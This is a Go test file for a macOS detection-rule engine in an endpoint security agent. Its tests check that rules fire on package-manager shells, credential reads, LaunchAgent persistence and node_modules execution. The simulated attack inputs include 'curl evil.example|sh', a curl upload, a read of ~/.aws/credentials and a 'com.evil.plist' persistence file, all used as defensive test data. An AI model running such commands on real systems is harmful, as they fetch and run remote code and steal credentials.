// Unless explicitly stated otherwise all files in this repository are licensed
// under the Apache License Version 2.0.
// This product includes software developed at Datadog (https://www.datadoghq.com/).
// Copyright 2026-present Datadog, Inc.

//go:build unix

package darwin

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/DataDog/datadog-agent/pkg/security/secl/compiler/eval"
)

func TestPolicyLoads(t *testing.T) {
	tr := newTestTranslator(t)

	rs, err := NewRuleSet("policies", func() eval.Event { return tr.newEvent() })
	require.NoError(t, err, "the PoC policy must load against the darwin model")

	ids := map[string]bool{}
	for _, rule := range rs.GetRules() {
		ids[rule.ID] = true
	}
	assert.True(t, ids["macos_pkg_manager_spawns_shell"], "rule 1 must load")
	assert.True(t, ids["macos_pkg_manager_reads_credentials"], "rule 2 must load")
}

// TestShellUnderPackageManagerFires drives the exact tree the demo will show:
// npm -> sh. It is the end-to-end proof that translation plus the rule engine
// produce a match.
func TestShellUnderPackageManagerFires(t *testing.T) {
	tr := newTestTranslator(t)

	rec := &MatchRecorder{}
	rs, err := NewRuleSet("policies", func() eval.Event { return tr.newEvent() })
	require.NoError(t, err)
	rs.AddListener(rec)

	// npm, then a shell forked and exec'd underneath it.
	_, err = tr.Translate(execMessage(t, 700, 1, "/usr/local/bin/npm", []string{"npm", "install"}))
	require.NoError(t, err)
	_, err = tr.Translate(forkMessage(t, 701, 700, "/usr/local/bin/npm"))
	require.NoError(t, err)

	ev, err := tr.Translate(execMessage(t, 701, 700, "/bin/sh", []string{"sh", "-c", "curl evil.example|sh"}))
	require.NoError(t, err)
	require.NotNil(t, ev)

	rs.Evaluate(ev)

	require.Len(t, rec.Matches(), 1, "the shell-under-npm rule must fire exactly once")
	assert.Equal(t, "macos_pkg_manager_spawns_shell", rec.Matches()[0].RuleID)
}

func TestUnrelatedShellDoesNotFire(t *testing.T) {
	tr := newTestTranslator(t)

	rec := &MatchRecorder{}
	rs, err := NewRuleSet("policies", func() eval.Event { return tr.newEvent() })
	require.NoError(t, err)
	rs.AddListener(rec)

	// A shell under a login shell, with no package manager anywhere in the tree.
	_, err = tr.Translate(execMessage(t, 800, 1, "/bin/zsh", []string{"-zsh"}))
	require.NoError(t, err)
	_, err = tr.Translate(forkMessage(t, 801, 800, "/bin/zsh"))
	require.NoError(t, err)

	ev, err := tr.Translate(execMessage(t, 801, 800, "/bin/sh", []string{"sh", "-c", "echo hi"}))
	require.NoError(t, err)
	rs.Evaluate(ev)

	assert.Empty(t, rec.Matches(), "no package manager in the tree means no match")
}

// TestDeepTreeUnderPackageManagerFires checks that the ancestor walk is not
// limited to the immediate parent: a real npm install nests several levels deep
// before reaching a shell.
func TestDeepTreeUnderPackageManagerFires(t *testing.T) {
	tr := newTestTranslator(t)

	rec := &MatchRecorder{}
	rs, err := NewRuleSet("policies", func() eval.Event { return tr.newEvent() })
	require.NoError(t, err)
	rs.AddListener(rec)

	// npm -> node -> node -> sh
	_, err = tr.Translate(execMessage(t, 900, 1, "/usr/local/bin/npm", []string{"npm", "install"}))
	require.NoError(t, err)
	_, err = tr.Translate(forkMessage(t, 901, 900, "/usr/local/bin/npm"))
	require.NoError(t, err)
	_, err = tr.Translate(execMessage(t, 901, 900, "/usr/local/bin/node", []string{"node", "install.js"}))
	require.NoError(t, err)
	_, err = tr.Translate(forkMessage(t, 902, 901, "/usr/local/bin/node"))
	require.NoError(t, err)

	ev, err := tr.Translate(execMessage(t, 902, 901, "/bin/bash", []string{"bash", "-c", "id"}))
	require.NoError(t, err)
	require.NotNil(t, ev)
	rs.Evaluate(ev)

	require.Len(t, rec.Matches(), 1, "a shell several levels below npm must still fire")
	assert.Equal(t, "macos_pkg_manager_spawns_shell", rec.Matches()[0].RuleID)
}

// TestScriptNamedPackageManagerFiresRule is the case that matters in the real
// world and that a live run proved was broken: npm is a #!/usr/bin/env node
// script, so Endpoint Security reports the interpreter as the executable and the
// package manager was invisible to the rule. The message shapes here are taken
// from a real capture.
func TestScriptNamedPackageManagerFiresRule(t *testing.T) {
	tr := newTestTranslator(t)

	rec := &MatchRecorder{}
	rs, err := NewRuleSet("policies", func() eval.Event { return tr.newEvent() })
	require.NoError(t, err)
	rs.AddListener(rec)

	// A shebang script named npm: ES reports /bin/sh as the executable.
	_, err = tr.Translate(execMessageScript(t, 1264, 1,
		"/bin/sh", "/private/tmp/fake-b/npm", []string{"/bin/sh", "/private/tmp/fake-b/npm"}))
	require.NoError(t, err)

	// It forks a child, which execs a shell.
	_, err = tr.Translate(forkMessage(t, 1265, 1264, "/bin/sh"))
	require.NoError(t, err)

	ev, err := tr.Translate(execMessage(t, 1265, 1264, "/bin/sh", []string{"sh", "-c", "echo pwned"}))
	require.NoError(t, err)
	require.NotNil(t, ev)

	rs.Evaluate(ev)

	require.Len(t, rec.Matches(), 1,
		"a shell spawned by a SCRIPT named npm must fire, since real npm is a script")
	assert.Equal(t, "macos_pkg_manager_spawns_shell", rec.Matches()[0].RuleID)
}

// TestAllFourPoCRulesLoad checks the example policy loads, including the
// two that depend on file events.
func TestAllFourPoCRulesLoad(t *testing.T) {
	tr := newTestTranslator(t)

	rs, err := NewRuleSet("policies", func() eval.Event { return tr.newEvent() })
	require.NoError(t, err)

	ids := map[string]bool{}
	for _, rule := range rs.GetRules() {
		ids[rule.ID] = true
	}
	for _, want := range []string{
		"macos_pkg_manager_spawns_shell",
		"macos_pkg_manager_reads_credentials",
		"macos_launch_agent_persistence",
		"macos_exec_from_node_modules",
	} {
		assert.True(t, ids[want], "rule %s must load", want)
	}
}

// TestCredentialReadUnderPackageManagerFires exercises the rule end to end. It only
// became reachable once open events existed; before that the rule loaded and could
// never match.
func TestCredentialReadUnderPackageManagerFires(t *testing.T) {
	tr := newTestTranslator(t)

	rec := &MatchRecorder{}
	rs, err := NewRuleSet("policies", func() eval.Event { return tr.newEvent() })
	require.NoError(t, err)
	rs.AddListener(rec)

	_, err = tr.Translate(execMessage(t, 710, 1, "/usr/local/bin/npm", []string{"npm", "install"}))
	require.NoError(t, err)
	_, err = tr.Translate(forkMessage(t, 711, 710, "/usr/local/bin/npm"))
	require.NoError(t, err)
	_, err = tr.Translate(execMessage(t, 711, 710, "/usr/bin/curl", []string{"curl", "-T", "-"}))
	require.NoError(t, err)

	ev, err := tr.Translate(openMessage(t, 711, "/Users/someone/.aws/credentials"))
	require.NoError(t, err)
	require.NotNil(t, ev)

	rs.Evaluate(ev)

	require.Len(t, rec.Matches(), 1, "reading ~/.aws/credentials under npm must fire")
	assert.Equal(t, "macos_pkg_manager_reads_credentials", rec.Matches()[0].RuleID)
}

// TestLaunchAgentPersistenceFires exercises the path rule. Endpoint Security reports the
// creation as a new_path destination, which the translator maps onto an open.
func TestLaunchAgentPersistenceFires(t *testing.T) {
	tr := newTestTranslator(t)

	rec := &MatchRecorder{}
	rs, err := NewRuleSet("policies", func() eval.Event { return tr.newEvent() })
	require.NoError(t, err)
	rs.AddListener(rec)

	_, err = tr.Translate(execMessage(t, 720, 1, "/bin/sh", []string{"sh"}))
	require.NoError(t, err)

	ev, err := tr.Translate(createMessage(t, 720, "/Users/someone/Library/LaunchAgents", "com.evil.plist"))
	require.NoError(t, err)
	require.NotNil(t, ev)

	rs.Evaluate(ev)

	require.Len(t, rec.Matches(), 1, "writing a LaunchAgents plist must fire")
	assert.Equal(t, "macos_launch_agent_persistence", rec.Matches()[0].RuleID)
}

// TestExecFromNodeModulesFires exercises the path rule for dependencies.
func TestExecFromNodeModulesFires(t *testing.T) {
	tr := newTestTranslator(t)

	rec := &MatchRecorder{}
	rs, err := NewRuleSet("policies", func() eval.Event { return tr.newEvent() })
	require.NoError(t, err)
	rs.AddListener(rec)

	ev, err := tr.Translate(execMessage(t, 730, 1,
		"/Users/someone/proj/node_modules/.bin/postinstall", []string{"postinstall"}))
	require.NoError(t, err)
	require.NotNil(t, ev)

	rs.Evaluate(ev)

	require.Len(t, rec.Matches(), 1, "executing from node_modules must fire")
	assert.Equal(t, "macos_exec_from_node_modules", rec.Matches()[0].RuleID)
}

// TestNodeModulesRuleMissesDeepNesting documents a SECL limitation with executable
// evidence rather than prose, because anyone extending these rules will hit it.
//
// Globs on .path fields cannot express "this component appears anywhere": `*` is
// single-level, `**` is only valid at the end of a pattern, and regular
// expressions are rejected on .path fields. The rule therefore enumerates depths,
// and anything nested deeper is missed.
//
// If SECL gains a way to express this, the second assertion fails and the rule
// should be simplified -- that would be good news.
func TestNodeModulesRuleMissesDeepNesting(t *testing.T) {
	tr := newTestTranslator(t)

	rec := &MatchRecorder{}
	rs, err := NewRuleSet("policies", func() eval.Event { return tr.newEvent() })
	require.NoError(t, err)
	rs.AddListener(rec)

	// Within the enumerated depths: matches.
	ev, err := tr.Translate(execMessage(t, 750, 1,
		"/Users/someone/a/b/node_modules/.bin/x", []string{"x"}))
	require.NoError(t, err)
	rs.Evaluate(ev)
	assert.Len(t, rec.Matches(), 1, "a normally-nested project must match")

	// Deeper than the enumeration: missed.
	rec.Reset()
	ev, err = tr.Translate(execMessage(t, 751, 1,
		"/Users/someone/a/b/c/d/e/f/node_modules/.bin/x", []string{"x"}))
	require.NoError(t, err)
	rs.Evaluate(ev)
	assert.Empty(t, rec.Matches(),
		"KNOWN GAP: SECL globs cannot match a path component at arbitrary depth")
}

// TestUnrelatedFileReadDoesNotFire keeps the credential rule honest: the path
// alone is not enough, a package manager must be in the tree.
func TestUnrelatedFileReadDoesNotFire(t *testing.T) {
	tr := newTestTranslator(t)

	rec := &MatchRecorder{}
	rs, err := NewRuleSet("policies", func() eval.Event { return tr.newEvent() })
	require.NoError(t, err)
	rs.AddListener(rec)

	// A login shell reading its own credentials file, no package manager involved.
	_, err = tr.Translate(execMessage(t, 740, 1, "/bin/zsh", []string{"-zsh"}))
	require.NoError(t, err)

	ev, err := tr.Translate(openMessage(t, 740, "/Users/someone/.aws/credentials"))
	require.NoError(t, err)
	rs.Evaluate(ev)

	assert.Empty(t, rec.Matches(), "no package manager in the tree means no match")
}

// TestPolicyRejectsUnsupportedField proves NewDarwinModel's gate works: a policy
// field darwin never populates must fail to load rather than load and silently
// never match.
func TestPolicyRejectsUnsupportedField(t *testing.T) {
	tr := newTestTranslator(t)

	dir := t.TempDir()
	writePolicy(t, dir, `
rules:
  - id: uses_a_field_darwin_never_fills
    expression: bpf.cmd == 1
`)

	_, err := NewRuleSet(dir, func() eval.Event { return tr.newEvent() })
	assert.Error(t, err, "a field outside the supported namespaces must be rejected at load time")
}

// TestEmptyPolicyDirIsAnError guards against a silently inert collector.
func TestEmptyPolicyDirIsAnError(t *testing.T) {
	tr := newTestTranslator(t)

	_, err := NewRuleSet(t.TempDir(), func() eval.Event { return tr.newEvent() })
	assert.Error(t, err, "loading no rules at all must be an error, not a quiet no-op")
}

func writePolicy(t *testing.T, dir, content string) {
	t.Helper()
	require.NoError(t, os.WriteFile(filepath.Join(dir, "test.policy"), []byte(content), 0o600))
}
